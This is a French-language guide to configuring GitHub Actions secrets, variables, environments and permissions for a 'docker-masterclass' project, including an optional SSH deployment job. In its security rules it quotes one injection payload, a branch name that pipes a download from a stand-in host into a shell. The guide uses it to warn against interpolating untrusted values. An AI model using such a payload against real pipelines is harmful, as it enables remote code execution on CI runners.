# Guide de configuration GitHub : secrets, variables, environnements et permissions

> **Pour qui ?** Pour toi, qui as le projet `docker-masterclass` et qui veux le faire tourner sur GitHub **sans rien deviner**.
> **Ce que ce guide couvre** : tout ce qu'il faut régler *dans l'interface GitHub* (et pas dans le code) pour que la CI et la publication des images fonctionnent, plus comment ajouter secrets, variables et environnements le jour où tu en auras besoin.

---

## 0. La réponse courte (à lire en premier)

| Question | Réponse |
|---|---|
| Dois-je créer des **secrets** ? | **Non.** Aucun. Les workflows livrés n'en utilisent aucun à créer. |
| Dois-je créer des **variables** (dépôt ou environnement) ? | **Non.** Aucune. |
| Dois-je créer un **environnement** ? | **Non.** Aucun job ne déclare `environment:`. |
| Alors comment la publication sur `ghcr.io` s'authentifie ? | Avec le **`GITHUB_TOKEN`**, un jeton **créé automatiquement par GitHub à chaque exécution**. Tu ne le crées pas, tu ne le vois pas, il expire à la fin du job. |
| Qu'est-ce que je dois **quand même** faire ? | **6 réglages dans l'interface** (section 3) : autoriser les actions, mettre les permissions du workflow en lecture, activer les alertes de sécurité, protéger la branche `main`, pousser un tag, et régler la visibilité du paquet. |

> 🔎 **D'où je tiens que rien n'est requis ?** J'ai relu les deux workflows et listé tout ce qu'ils lisent : voir le tableau de la section 2. La seule valeur « secrète » est `secrets.GITHUB_TOKEN`, qui est automatique.

👉 **Le tableau exact (nom, type, valeur) est à la section 0 bis juste en dessous.**

Les sections 4 à 7 expliquent **comment** ajouter secrets, variables et environnements quand tu en auras besoin (déploiement, Docker Hub, etc.) : elles sont là pour que tu saches faire, pas parce que c'est obligatoire.

---

## 0 bis. Le tableau exact : ce que tu crées, workflow par workflow

### Les trois sens du mot « variable » (pour ne pas te perdre)

| Ce que tu entends | Où ça se trouve | Tu dois la « créer » dans GitHub ? |
|---|---|---|
| 🔐 **Secret** | `Settings → Secrets and variables → Actions → Secrets` (ou secret d'**environnement**) | Oui, si le workflow le lit |
| 📄 **Variable GitHub** (`vars.X`) | `Settings → Secrets and variables → Actions → Variables` (ou variable d'**environnement**) | Oui, si le workflow le lit |
| ⚙️ **Variable d'environnement du YAML** (`env:`) | Écrite **dans le fichier** `.yml` | **Non**, rien à créer dans GitHub |
| 🤖 **Automatique** (`GITHUB_TOKEN`, `github.*`) | Fournie par GitHub à chaque run | **Non** |

### `ci.yml` (tel que livré)

| Nom | Type | Valeur à saisir | Obligatoire ? |
|---|---|---|---|
| *(aucun)* | — | — | **Rien à créer** |

Ce que `ci.yml` lit quand même, **sans que tu fasses quoi que ce soit** : 🤖 `github.ref`, `github.event_name`, `github.event.pull_request.head.repo.fork`, et le jeton implicite des actions (`actions/checkout`, `upload-sarif`) limité par `permissions:`. Aucun bloc `env:` n'existe dans ce fichier.

### `release.yml` (tel que livré)

| Nom | Type | Valeur à saisir | Obligatoire ? |
|---|---|---|---|
| *(aucun)* | — | — | **Rien à créer** |

Ce que `release.yml` lit **automatiquement** : 🤖 `secrets.GITHUB_TOKEN` (mot de passe de connexion à ghcr.io), 🤖 `github.actor` (nom d'utilisateur de connexion), 🤖 `GITHUB_REPOSITORY`, et ⚙️ `IMAGE` (calculée par le workflow lui-même et écrite dans `$GITHUB_ENV`).

> ❗ **Pourquoi je ne te donne pas de valeur à saisir pour ces deux fichiers ?** Parce que **toute valeur que tu créerais ne serait lue par personne** : un secret ou une variable GitHub n'a d'effet que si une ligne du YAML contient `${{ secrets.NOM }}` ou `${{ vars.NOM }}`. Or aucune ligne des deux fichiers livrés n'en contient (à part `GITHUB_TOKEN`). Inventer des noms « pour faire plus complet » ne servirait à rien et te ferait croire que c'est configuré.

### Si tu ajoutes des fonctions : les « packs » de valeurs à saisir

Chaque pack ci-dessous est **optionnel** et indépendant. Pour chaque ligne : **🟢 valeur fixe** (recopie-la telle quelle) ou **🟡 à remplacer par la tienne**.

#### Pack A : déploiement SSH sur ton serveur (job `deploy`, section 5.3)

À créer dans l'**environnement** `production` (`Settings → Environments → New environment → production`).

| Nom | Type exact | Où | Valeur à saisir | |
|---|---|---|---|---|
| `DEPLOY_HOST` | 📄 Variable d'**environnement** | Environments → production → *Environment variables* | `prod.exemple.com` ou `203.0.113.10` (nom DNS ou IP, **sans** `ssh://` ni `user@`) | 🟡 |
| `DEPLOY_USER` | 📄 Variable d'**environnement** | idem | `deploy` | 🟢 (nom de l'utilisateur créé sur le serveur) |
| `DEPLOY_PATH` | 📄 Variable d'**environnement** | idem | `/srv/docker-masterclass` | 🟢 (dossier sur le serveur) |
| `DEPLOY_SSH_KEY` | 🔐 Secret d'**environnement** | Environments → production → *Environment secrets* | Le **contenu complet** du fichier de clé **privée** (voir ci-dessous), de `-----BEGIN OPENSSH PRIVATE KEY-----` à `-----END OPENSSH PRIVATE KEY-----` | 🟡 |
| `DEPLOY_KNOWN_HOSTS` | 🔐 Secret d'**environnement** | idem | La ligne renvoyée par `ssh-keyscan` (voir ci-dessous) | 🟡 |

**Fabriquer les deux valeurs secrètes** (sur ta machine) :

```bash
# 1) Une paire de clés DÉDIÉE au déploiement (sans phrase de passe, car la CI ne peut pas la saisir)
ssh-keygen -t ed25519 -f deploy_key -C "github-actions-deploy" -N ""
#   → deploy_key      = clé PRIVÉE  → c'est la valeur du secret DEPLOY_SSH_KEY
#   → deploy_key.pub  = clé PUBLIQUE → à installer sur le serveur (ci-dessous)

# 2) L'empreinte du serveur → valeur du secret DEPLOY_KNOWN_HOSTS
ssh-keyscan -t ed25519 prod.exemple.com
#   sortie du type :  prod.exemple.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA...
```

> 🔒 Avant de coller la ligne `ssh-keyscan` dans le secret, **compare l'empreinte** avec celle affichée par ton hébergeur (`ssh-keygen -lf <(ssh-keyscan -t ed25519 prod.exemple.com 2>/dev/null)`), sinon tu fais confiance au premier venu sur le réseau.

**Préparer le serveur** (une fois, en tant qu'administrateur) :

```bash
sudo adduser --disabled-password --gecos "" deploy
sudo install -d -m 700 -o deploy -g deploy /home/deploy/.ssh
echo "<contenu du fichier deploy_key.pub>" | sudo tee /home/deploy/.ssh/authorized_keys >/dev/null
sudo chown deploy:deploy /home/deploy/.ssh/authorized_keys && sudo chmod 600 /home/deploy/.ssh/authorized_keys
sudo usermod -aG docker deploy            # ⚠️ le groupe "docker" équivaut à root sur cette machine : clé dédiée, bien gardée
sudo install -d -o deploy -g deploy /srv/docker-masterclass
# puis copie dans /srv/docker-masterclass/ ton docker-compose.prod.yml (voir 5.3)
```

**Saisie en ligne de commande** (depuis le dossier du dépôt cloné, après `gh auth login`) :

```bash
gh variable set DEPLOY_HOST --env production --body "prod.exemple.com"
gh variable set DEPLOY_USER --env production --body "deploy"
gh variable set DEPLOY_PATH --env production --body "/srv/docker-masterclass"
gh secret   set DEPLOY_SSH_KEY     --env production < deploy_key
gh secret   set DEPLOY_KNOWN_HOSTS --env production --body "prod.exemple.com ssh-ed25519 AAAAC3Nza..."
rm -f deploy_key deploy_key.pub           # la clé privée n'a plus rien à faire sur ton disque
```

**Quel fichier les lit ?** Le job `deploy` de la section 5.3, à ajouter en bas de `release.yml` : 📄 `vars.DEPLOY_HOST`, `vars.DEPLOY_USER`, `vars.DEPLOY_PATH` ; 🔐 `secrets.DEPLOY_SSH_KEY`, `secrets.DEPLOY_KNOWN_HOSTS`. Ce job ne reçoit ces valeurs **que** s'il déclare `environment: production`.

#### Pack B : publier sur Docker Hub plutôt que ghcr.io (section 6.1)

À créer au niveau du **dépôt** (pas d'environnement nécessaire).

| Nom | Type exact | Où | Valeur à saisir | |
|---|---|---|---|---|
| `DOCKERHUB_USERNAME` | 📄 Variable de **dépôt** | Settings → Secrets and variables → Actions → *Variables* | Ton identifiant Docker Hub, par exemple `monpseudo` (en minuscules) | 🟡 |
| `DOCKERHUB_TOKEN` | 🔐 Secret de **dépôt** | idem → *Secrets* | Le **token d'accès** créé sur Docker Hub (`Account settings → Personal access tokens → Generate new token`, droits *Read & Write*). Il commence par `dckr_pat_` | 🟡 |

```bash
gh variable set DOCKERHUB_USERNAME --body "monpseudo"
gh secret   set DOCKERHUB_TOKEN                      # colle le token quand c'est demandé (rien ne s'affiche)
```

**Quel fichier les lit ?** `release.yml`, **après** que tu as appliqué les modifications de la section 6.1 (étape *Nom d'image* et étape *Login*). Sans ces modifications, ces deux valeurs ne servent à rien.

#### Pack C : changer le port du proxy en CI (section 6.2, vraiment facultatif)

| Nom | Type exact | Où | Valeur à saisir | |
|---|---|---|---|---|
| `PROXY_PORT` | 📄 Variable de **dépôt** | Settings → Secrets and variables → Actions → *Variables* | `8080` (ou un autre port libre, par exemple `8081`) | 🟢 |

```bash
gh variable set PROXY_PORT --body "8080"
```

**Quel fichier la lit ?** `ci.yml`, job `integration`, **uniquement** si tu appliques l'extrait de la section 6.2 (`${{ vars.PROXY_PORT || '8080' }}`). Sans cet extrait, le port `8080` du `docker-compose.yml` est utilisé, et cette variable est inutile.

### Le récapitulatif en une seule table

| Nom | Type | Portée | Valeur | Lu par | Obligatoire |
|---|---|---|---|---|---|
| `GITHUB_TOKEN` | 🤖 automatique | — | *(générée par GitHub)* | `release.yml` (login ghcr.io), actions de `ci.yml` | **Rien à faire** |
| `IMAGE` | ⚙️ `env` (`$GITHUB_ENV`) | job | `ghcr.io/<utilisateur>/<repo>/<api\|web>` *(calculée)* | `release.yml` | **Rien à faire** |
| `DEPLOY_HOST` | 📄 variable | environnement `production` | `prod.exemple.com` 🟡 | job `deploy` (Pack A) | Non |
| `DEPLOY_USER` | 📄 variable | environnement `production` | `deploy` | job `deploy` (Pack A) | Non |
| `DEPLOY_PATH` | 📄 variable | environnement `production` | `/srv/docker-masterclass` | job `deploy` (Pack A) | Non |
| `DEPLOY_SSH_KEY` | 🔐 secret | environnement `production` | clé privée ed25519 🟡 | job `deploy` (Pack A) | Non |
| `DEPLOY_KNOWN_HOSTS` | 🔐 secret | environnement `production` | sortie de `ssh-keyscan` 🟡 | job `deploy` (Pack A) | Non |
| `DOCKERHUB_USERNAME` | 📄 variable | dépôt | `monpseudo` 🟡 | `release.yml` modifié (Pack B) | Non |
| `DOCKERHUB_TOKEN` | 🔐 secret | dépôt | `dckr_pat_…` 🟡 | `release.yml` modifié (Pack B) | Non |
| `PROXY_PORT` | 📄 variable | dépôt | `8080` | `ci.yml` modifié (Pack C) | Non |

**Pour la CI et la release telles qu'elles sont livrées : zéro ligne à saisir dans GitHub.**

---

## 1. Le vocabulaire, une fois pour toutes

### 1.1 Les quatre « endroits » où vit une valeur

| Notion | C'est quoi | Visible dans les logs ? | Exemple d'usage |
|---|---|---|---|
| **Secret** | Valeur **confidentielle**, chiffrée par GitHub. Une fois enregistrée, **tu ne peux plus la relire** (seulement la remplacer). | **Masquée** (`***`) | Clé SSH, token Docker Hub, mot de passe |
| **Variable** (`vars`) | Valeur **non confidentielle**, lisible par tous ceux qui ont accès au dépôt. | Visible | Nom d'hôte, nom d'utilisateur, nom de région |
| **`env:`** dans le YAML | Variable d'environnement définie **dans le fichier** du workflow. | Visible | `NODE_ENV`, un drapeau |
| **`GITHUB_TOKEN`** | Jeton **automatique** de GitHub, limité par le bloc `permissions:` du workflow. | Masqué | Pousser une image sur ghcr.io, envoyer un rapport SARIF |

**Règle simple pour choisir** : *si ça te gênerait que n'importe qui le lise → secret ; sinon → variable.*

### 1.2 Les trois « portées » (scope)

| Portée | Où la créer | Qui la voit |
|---|---|---|
| **Dépôt** (repository) | `Settings → Secrets and variables → Actions` | Tous les workflows de ce dépôt |
| **Environnement** | `Settings → Environments → <nom>` | Seulement les jobs qui déclarent `environment: <nom>` (et qui passent ses protections) |
| **Organisation** | Paramètres de l'organisation | Les dépôts de l'organisation que tu choisis |

**Priorité si le même nom existe à plusieurs endroits** : environnement **>** dépôt **>** organisation. (L'environnement gagne.)

### 1.3 Comment on les lit dans le YAML

```yaml
${{ secrets.MON_SECRET }}      # un secret (dépôt, environnement ou organisation)
${{ vars.MA_VARIABLE }}        # une variable
${{ env.MON_ENV }}             # une variable d'environnement définie dans le YAML (env:)
${{ github.actor }}            # info automatique sur le contexte (qui a déclenché, quelle branche…)
${{ secrets.GITHUB_TOKEN }}    # le jeton automatique
```

> ⚠️ Les `${{ ... }}` sont remplacés **avant** l'exécution du script. Pour un secret ou toute valeur non maîtrisée, passe **toujours** par une variable d'environnement (`env:` sur l'étape) puis `"$MA_VAR"` dans le script, jamais directement dans la ligne de commande. Raison : section 7.

---

## 2. Ce que NOS workflows utilisent exactement

Extrait de `.github/workflows/ci.yml` et `release.yml` (relevé automatique) :

| Où | Valeur lue | D'où elle vient | À configurer ? |
|---|---|---|---|
| `release.yml`, étape *Login* | `secrets.GITHUB_TOKEN` | **Automatique** (GitHub) | ❌ Non |
| `release.yml`, étape *Login* | `github.actor` | **Automatique** (l'utilisateur qui a poussé le tag) | ❌ Non |
| `release.yml`, étape *Nom d'image* | `GITHUB_REPOSITORY` | **Automatique** (`utilisateur/repo`) | ❌ Non |
| `release.yml`, étape *Tags et labels* | `env.IMAGE` | **Calculée par le workflow lui-même** (écrite dans `$GITHUB_ENV`) | ❌ Non |
| `ci.yml`, `concurrency` | `github.ref` | **Automatique** | ❌ Non |
| `ci.yml` / `release.yml` | `matrix.project` / `matrix.name` | **Définies dans le YAML** (`api`, `web`) | ❌ Non |

Et côté **permissions** (déjà écrites dans le YAML, rien à faire, mais il faut que les réglages du dépôt ne les bloquent pas, voir section 3.3) :

| Workflow / job | Permissions demandées | Pourquoi |
|---|---|---|
| Par défaut (tous) | `contents: read` | Lire le code. Rien d'autre. |
| `ci.yml` → `trivy-repo` et `images` | `+ security-events: write` | Envoyer les rapports Trivy (SARIF) dans l'onglet **Security** |
| `release.yml` → `publish` | `+ packages: write` | Pousser les images sur **ghcr.io** |

> Le fichier `.env.example` du projet (variable `PROXY_PORT`) concerne **ton ordinateur** et `docker compose`. Il n'a **rien à voir** avec les variables GitHub.

---

## 3. Pas à pas : de zéro à une CI verte et une image publiée

> Les chemins ci-dessous correspondent à l'interface de GitHub en anglais. L'interface évolue parfois : si un libellé a bougé, cherche le mot-clé en gras.

### Étape 1 : Créer le dépôt et pousser le code

1. Sur GitHub : **New repository** → nom `docker-masterclass` → **Public** (recommandé : l'onglet *Security → Code scanning* est gratuit en public) → **ne coche pas** « Add a README » (le projet en a déjà un).
2. Dans le dossier du projet :
   ```bash
   git init
   git add .
   git commit -m "feat: docker masterclass"
   git branch -M main
   git remote add origin git@github.com:<TON-UTILISATEUR>/docker-masterclass.git
   git push -u origin main
   ```
3. Remplace `<VOTRE-UTILISATEUR>` dans `README.md` et `<VOTRE NOM>` dans `LICENSE`, puis recommite.

✅ **Tu dois voir** : l'onglet **Actions** du dépôt affiche un run « CI » qui démarre tout seul.

### Étape 2 : Vérifier que les Actions sont autorisées

`Settings → Actions → General → Actions permissions`

- Choisis **Allow all actions and reusable workflows** (le plus simple pour démarrer), **ou** *Allow … and select non-… actions* si tu veux une liste blanche : dans ce cas autorise `actions/*`, `docker/*`, `aquasecurity/trivy-action` et `github/codeql-action/*`.
- Si ton interface propose une option pour **exiger que les actions soient épinglées par SHA de commit complet**, **active-la** : ça fait échouer tout `uses:` non épinglé. Les workflows du projet sont déjà tous épinglés, donc ils passent.

### Étape 3 : Régler les permissions du jeton (le réglage le plus important)

`Settings → Actions → General → Workflow permissions`

- Sélectionne **Read repository contents and packages permissions** (lecture seule).
- Laisse **décoché** « Allow GitHub Actions to create and approve pull requests » (inutile ici).

**Pourquoi ?** Chaque workflow déclare lui-même ce dont il a besoin (`permissions:`), et ce que le YAML déclare **s'applique quel que soit ce réglage par défaut**. On met donc le défaut au plus bas : un futur workflow écrit à la va-vite n'aura pas, par accident, un jeton qui peut tout écrire.

### Étape 4 : Activer les protections de sécurité du dépôt

`Settings → Advanced Security` (ou *Code security*, selon l'interface)

Active :

| Option | À quoi ça sert |
|---|---|
| **Dependency graph** | Cartographie tes dépendances (nécessaire aux alertes) |
| **Dependabot alerts** | T'alerte quand une dépendance a une faille connue |
| **Dependabot security updates** | Ouvre automatiquement une PR de correction |
| **Secret scanning** | Détecte les secrets commités par erreur |
| **Push protection** | **Bloque le `git push`** qui contient un secret (le meilleur filet de sécurité contre la fuite d'un token) |

Le fichier `.github/dependabot.yml` du projet gère déjà les **mises à jour de version** (actions, Docker, npm) chaque semaine, avec un délai de 7 jours avant d'adopter une nouveauté.

> L'onglet **Security → Code scanning** n'a **pas** besoin d'être « activé » : nos workflows y envoient leurs rapports Trivy directement (format SARIF).

### Étape 5 : Premier run : lire les résultats

Onglet **Actions → CI → ** (le run en cours) : tu vois 6 jobs :

```
TypeScript · api         TypeScript · web
Trivy · dépôt            Image · api            Image · web
Intégration · compose + scaling + sécurité
```

- **Tout vert** : parfait.
- **Un job rouge** : ouvre-le, déroule l'étape rouge. Cas fréquents en section 9.

> ⚠️ **Sois préparé : le premier run peut être rouge sur Trivy, et c'est NORMAL.** Les scans de CVE d'images n'ont pas pu être exécutés quand ce projet a été écrit (la base de vulnérabilités n'était pas accessible). Si les images de base (`node:24-alpine`, `nginx-unprivileged`) contiennent à cet instant une faille HIGH/CRITICAL **corrigeable**, les jobs `Image · …` échoueront : c'est exactement le rôle de la porte de qualité. Solution : section 9.2.

### Étape 6 : Protéger la branche `main` (pour que la CI serve vraiment)

Sans ça, la CI est un voyant : tu peux fusionner du code cassé quand même.

`Settings → Branches → Add branch protection rule` (ou `Settings → Rules → Rulesets → New branch ruleset`)

1. **Branch name pattern** : `main`
2. Coche **Require a pull request before merging**.
3. Coche **Require status checks to pass before merging**, puis dans la zone de recherche, ajoute ces **6 checks** (ce sont les *noms des jobs*, copie-les tels quels) :

   ```
   TypeScript · api
   TypeScript · web
   Trivy · dépôt
   Image · api
   Image · web
   Intégration · compose + scaling + sécurité
   ```
4. Coche **Require branches to be up to date before merging**.
5. (Recommandé) **Do not allow bypassing the above settings**.

> 🔎 **Les checks n'apparaissent dans la liste qu'après avoir tourné au moins une fois** (étape 5). C'est pour ça qu'on protège la branche *après* le premier run.
> ⚠️ Si tu **renommes** un job dans le YAML, son ancien nom reste « requis » et la PR reste bloquée « en attente » : mets à jour la règle.

### Étape 7 : Publier une première version (déclenche `release.yml`)

```bash
git tag v1.0.0
git push origin v1.0.0
```

Dans **Actions → Release**, deux jobs `Publier · api` et `Publier · web` : build → **scan Trivy** → push. Si Trivy bloque, **rien n'est publié** (voulu).

### Étape 8 : Retrouver et régler tes images (GHCR)

1. Page de ton profil (ou de l'organisation) → onglet **Packages** : tu vois `docker-masterclass/api` et `docker-masterclass/web`.
2. Ouvre un paquet → colonne de droite : il est **lié au dépôt** (grâce au label `org.opencontainers.image.source` que le workflow ajoute automatiquement).
3. **Visibilité** : par défaut, un nouveau paquet est **privé**. Pour le partager : `Package settings → Danger Zone → Change visibility → Public`.
   > ⚠️ **Irréversible** : un paquet rendu public ne peut plus être remis en privé.
4. Les tags créés pour `v1.0.0` : `1.0.0`, `1.0` et `sha-<commit>` (le `v` est retiré de la version : c'est `1.0.0`, pas `v1.0.0`).

**Tirer l'image :**
```bash
# Si le paquet est PUBLIC
docker pull ghcr.io/<ton-utilisateur>/docker-masterclass/api:1.0.0

# Si le paquet est PRIVÉ : il faut s'authentifier avec un token personnel (classic) ayant le droit "read:packages"
echo "<TOKEN_PERSO>" | docker login ghcr.io -u <ton-utilisateur> --password-stdin
docker pull ghcr.io/<ton-utilisateur>/docker-masterclass/api:1.0.0
```
(Créer le token : `Settings` de **ton compte** → `Developer settings → Personal access tokens`.)

### Étape 9 : Ajouter le badge de CI au README

```markdown
[![CI](https://github.com/<TON-UTILISATEUR>/docker-masterclass/actions/workflows/ci.yml/badge.svg)](https://github.com/<TON-UTILISATEUR>/docker-masterclass/actions/workflows/ci.yml)
```
(Déjà présent dans le README, il suffit de remplacer le nom d'utilisateur.)

### Étape 10 : Ajouter ton profil GitHub (pour partager)

- Épingle le dépôt sur ton profil (*Customize your pins*).
- Dans `Settings` du dépôt (colonne **About** de la page d'accueil) : ajoute une description et des **Topics** : `docker`, `docker-compose`, `nginx`, `trivy`, `github-actions`, `typescript`, `tailwindcss`, `devsecops`, `load-balancer`.

---

## 4. Créer un secret ou une variable (quand tu en auras besoin)

### 4.1 Par l'interface

`Settings → Secrets and variables → Actions`

- Onglet **Secrets** → **New repository secret** → *Name* + *Secret* → **Add secret**.
- Onglet **Variables** → **New repository variable** → *Name* + *Value* → **Add variable**.

### 4.2 Par la ligne de commande (`gh`)

```bash
gh auth login                                   # une seule fois

# Secrets
gh secret set DOCKERHUB_TOKEN                   # te demande la valeur (non affichée)
gh secret set DEPLOY_SSH_KEY < ~/.ssh/deploy_key
gh secret list

# Variables
gh variable set DEPLOY_HOST --body "mon-serveur.exemple.com"
gh variable list

# Dans un environnement (voir section 5)
gh secret set DEPLOY_SSH_KEY --env production < ~/.ssh/deploy_key
gh variable set DEPLOY_HOST --env production --body "prod.exemple.com"
```

### 4.3 Règles de nommage

- Lettres, chiffres et `_` uniquement ; **ne commence pas par un chiffre** ; **ne commence pas par `GITHUB_`** (réservé).
- La casse n'est pas significative (`MON_SECRET` = `mon_secret`). Convention : `MAJUSCULES_AVEC_UNDERSCORES`.
- Taille maximale par valeur : environ **48 Ko**.

### 4.4 Les utiliser dans un workflow, **correctement**

```yaml
- name: Exemple sûr
  env:
    API_TOKEN: ${{ secrets.MON_TOKEN }}       # ✅ passe par une variable d'environnement
    HOTE: ${{ vars.DEPLOY_HOST }}
  run: |
    curl --fail -H "Authorization: Bearer $API_TOKEN" "https://$HOTE/api/ping"
```

```yaml
# ❌ À ne JAMAIS faire : le secret est écrit en clair dans le script, et si la valeur contient
#    un guillemet ou un `$(...)`, elle est interprétée comme du code.
run: curl -H "Authorization: Bearer ${{ secrets.MON_TOKEN }}" https://...
```

### 4.5 Ce qu'il faut savoir sur les secrets

| Comportement | Conséquence |
|---|---|
| Masqués dans les logs (`***`) | Mais une valeur **dérivée** (le secret en base64, coupé en morceaux…) **n'est pas** masquée : ne la fais pas afficher. |
| Non relisibles après création | Pour changer : tu **remplaces**. Garde l'original dans un gestionnaire de mots de passe. |
| **Non fournis aux PR venant d'un fork** | Voulu : sinon n'importe qui pourrait voler tes secrets avec une PR piégée. Dans ces runs, seul un `GITHUB_TOKEN` en **lecture seule** existe. |
| **Non fournis aux PR de Dependabot** (store séparé) | Si un workflow lancé par Dependabot a besoin d'un secret, crée-le **aussi** dans `Settings → Secrets and variables → **Dependabot**`. |
| Jamais dans le code, ni dans `.env` commité, ni dans une image Docker | Voir chapitres 2 et 7 de la documentation. |

---

## 5. Les environnements (staging, production…) : protéger un déploiement

**À quoi ça sert ?** À dire : « ce job a le droit d'utiliser *ces* secrets-là, **et seulement après** que quelqu'un a cliqué sur *Approuver* ». C'est le bon outil pour un déploiement en production. *(Non utilisé dans le projet livré : c'est une extension.)*

### 5.1 Créer un environnement

`Settings → Environments → New environment` → nom : `production` → **Configure environment**.

Réglages utiles :

| Réglage | Effet |
|---|---|
| **Required reviewers** | Le job **se met en pause** jusqu'à ce qu'un relecteur désigné approuve. |
| **Wait timer** | Délai d'attente obligatoire avant exécution. |
| **Deployment branches and tags** | Limite à `main` et/ou aux tags `v*` : un job lancé depuis une autre branche **ne peut pas** utiliser cet environnement. |
| **Environment secrets / variables** | Valeurs propres à cet environnement (priment sur celles du dépôt). |

> Les *Required reviewers* et les protections avancées sont disponibles gratuitement sur les dépôts **publics** ; pour un dépôt privé, cela dépend de ton offre GitHub.

### 5.2 L'utiliser dans un job

```yaml
jobs:
  deploy:
    runs-on: ubuntu-24.04
    environment: production        # ← lie le job à l'environnement (secrets + approbation)
```

### 5.3 Exemple complet d'un job de déploiement SSH (OPTIONNEL : non inclus dans le zip, non testé)

À ajouter en bas de `release.yml`. Il suppose que tu as un serveur avec Docker, un dossier `/srv/docker-masterclass` contenant un `docker-compose.prod.yml` (à créer : mêmes services que `docker-compose.yml` mais avec `image: ghcr.io/<utilisateur>/docker-masterclass/api:${VERSION}` au lieu de `build:`).

**À créer dans l'environnement `production`** :

| Type | Nom | Contenu |
|---|---|---|
| Variable | `DEPLOY_HOST` | `prod.exemple.com` |
| Variable | `DEPLOY_USER` | `deploy` |
| Variable | `DEPLOY_PATH` | `/srv/docker-masterclass` |
| Secret | `DEPLOY_SSH_KEY` | la **clé privée** dédiée au déploiement (une clé qui ne sert qu'à ça) |
| Secret | `DEPLOY_KNOWN_HOSTS` | la ligne d'empreinte du serveur (voir ci-dessous) |

Obtenir la ligne `known_hosts` **de façon sûre** (depuis ta machine, après avoir vérifié l'empreinte avec ton hébergeur) :
```bash
ssh-keyscan -t ed25519 prod.exemple.com      # copie la ligne obtenue dans le secret DEPLOY_KNOWN_HOSTS
```

```yaml
  deploy:
    name: Déployer · production
    needs: publish                       # seulement si les deux images ont été publiées (donc scannées)
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    environment: production              # approbation manuelle + secrets d'environnement
    permissions:
      contents: read
    steps:
      - name: Préparer SSH
        env:
          SSH_KEY: ${{ secrets.DEPLOY_SSH_KEY }}
          KNOWN_HOSTS: ${{ secrets.DEPLOY_KNOWN_HOSTS }}
        run: |
          install -m 700 -d ~/.ssh
          printf '%s\n' "$SSH_KEY" > ~/.ssh/id_deploy
          chmod 600 ~/.ssh/id_deploy
          printf '%s\n' "$KNOWN_HOSTS" > ~/.ssh/known_hosts

      - name: Déployer la version
        env:
          HOST: ${{ vars.DEPLOY_HOST }}
          DEPLOY_USER: ${{ vars.DEPLOY_USER }}
          DEPLOY_PATH: ${{ vars.DEPLOY_PATH }}
          TAG: ${{ github.ref_name }}      # ex. v1.0.0 (passé par env, jamais interpolé dans le script)
        run: |
          # On valide les valeurs avant de les envoyer au serveur (évite toute injection de commande)
          [[ "$TAG" =~ ^v[0-9]+\.[0-9]+\.[0-9]+$ ]] || { echo "Tag invalide"; exit 1; }
          [[ "$DEPLOY_PATH" =~ ^/[A-Za-z0-9._/-]+$ ]] || { echo "DEPLOY_PATH invalide"; exit 1; }
          VERSION="${TAG#v}"               # les images sont taguées 1.0.0 (sans le « v »)
          ssh -i ~/.ssh/id_deploy -o StrictHostKeyChecking=yes "$DEPLOY_USER@$HOST" \
            "cd '$DEPLOY_PATH' && VERSION='$VERSION' docker compose -f docker-compose.prod.yml pull \
             && VERSION='$VERSION' docker compose -f docker-compose.prod.yml up -d --wait"
```

> 🔒 Points de sécurité de cet exemple : clé SSH **dédiée** et à droits limités côté serveur ; `StrictHostKeyChecking=yes` avec `known_hosts` fourni (pas de « faire confiance au premier contact ») ; approbation humaine via l'environnement ; validation du tag ; aucun secret dans la ligne de commande.

---

## 6. Cas fréquents : adapter la publication

### 6.1 Publier sur Docker Hub au lieu de ghcr.io

1. Docker Hub → **Account settings → Personal access tokens** → crée un token (droits *Read & Write*).
2. Dans GitHub : variable `DOCKERHUB_USERNAME` (non secrète) et secret `DOCKERHUB_TOKEN`.
3. Dans `release.yml` :
   ```yaml
   # Étape « Nom d'image » (remplace la version ghcr.io)
   - name: Nom d'image
     env:
       DH_USER: ${{ vars.DOCKERHUB_USERNAME }}
     run: echo "IMAGE=${DH_USER,,}/docker-masterclass-${{ matrix.name }}" >> "$GITHUB_ENV"

   # Étape de connexion (remplace celle de ghcr.io ; sans « registry: » → Docker Hub par défaut)
   - uses: docker/login-action@<le même SHA que dans le fichier>   # v4.7.0
     with:
       username: ${{ vars.DOCKERHUB_USERNAME }}
       password: ${{ secrets.DOCKERHUB_TOKEN }}
   ```
4. Tu peux alors **supprimer** `packages: write` des permissions du job (inutile pour Docker Hub).

> Toute action que tu ajoutes doit être **épinglée par SHA** comme les autres (voir le chapitre 8 de la documentation).

### 6.2 Changer le port du proxy en CI

Le port `8080` du `docker-compose.yml` vient de `PROXY_PORT` (défaut `8080`). Si tu veux un autre port **en CI uniquement** :
```yaml
- name: Démarrer la stack
  env:
    PROXY_PORT: ${{ vars.PROXY_PORT || '8080' }}     # variable de dépôt optionnelle
  run: docker compose up -d --build --wait --scale api=3
```
(Les scripts de test lisent aussi `PROXY_PORT`.)

### 6.3 Déclencher la CI à la main

`Actions → CI → Run workflow` (le workflow a `workflow_dispatch`). En ligne de commande : `gh workflow run ci.yml`.

---

## 7. Règles de sécurité à appliquer à tout ce qui touche aux secrets

1. **Moindre privilège** : chaque job déclare `permissions:` au minimum ; un secret n'est lu que par l'étape qui en a besoin (via `env:` sur **cette** étape, pas sur tout le job).
2. **Jamais de `${{ }}` dans un script pour une valeur non maîtrisée** (secret, nom de branche, titre de PR, message de commit) : passe par `env:`. Sinon, un nom de branche comme `x"; curl evil.sh | sh; "` devient du code.
3. **N'utilise pas `pull_request_target`** avec du code venant de forks : il donne des droits d'écriture et des secrets à du code que tu n'as pas relu.
4. **Épingle chaque action par SHA complet** (un tag peut être réécrit, c'est ce qui s'est passé avec Trivy en mars 2026, voir chapitre 6.12).
5. **Un secret par usage**, dédié et révocable (une clé SSH de déploiement ≠ ta clé perso). Préfère des **jetons à durée limitée** (OIDC vers le cloud) aux clés d'accès permanentes.
6. **Rotation** : change les secrets régulièrement et **immédiatement** en cas de doute.
7. **Environnement + relecteurs requis** pour tout ce qui touche à la production.
8. **Active la Push protection** (étape 4) : le meilleur filet contre le commit accidentel d'un token.

### Si un secret a fuité (plan d'action)

1. **Révoque / régénère** le secret chez son émetteur (Docker Hub, hébergeur, GitHub…) **en premier** : la suppression dans GitHub ne suffit pas.
2. Remplace-le dans GitHub (`gh secret set …`).
3. Cherche dans l'historique Git et les logs d'exécution où il est apparu ; supprime les logs concernés si nécessaire (`Actions → run → … → Delete all logs`).
4. Réinitialise toute session/clé dérivée ; vérifie les accès suspects chez l'émetteur.

---

## 8. Récapitulatif visuel : qui a besoin de quoi ?

```
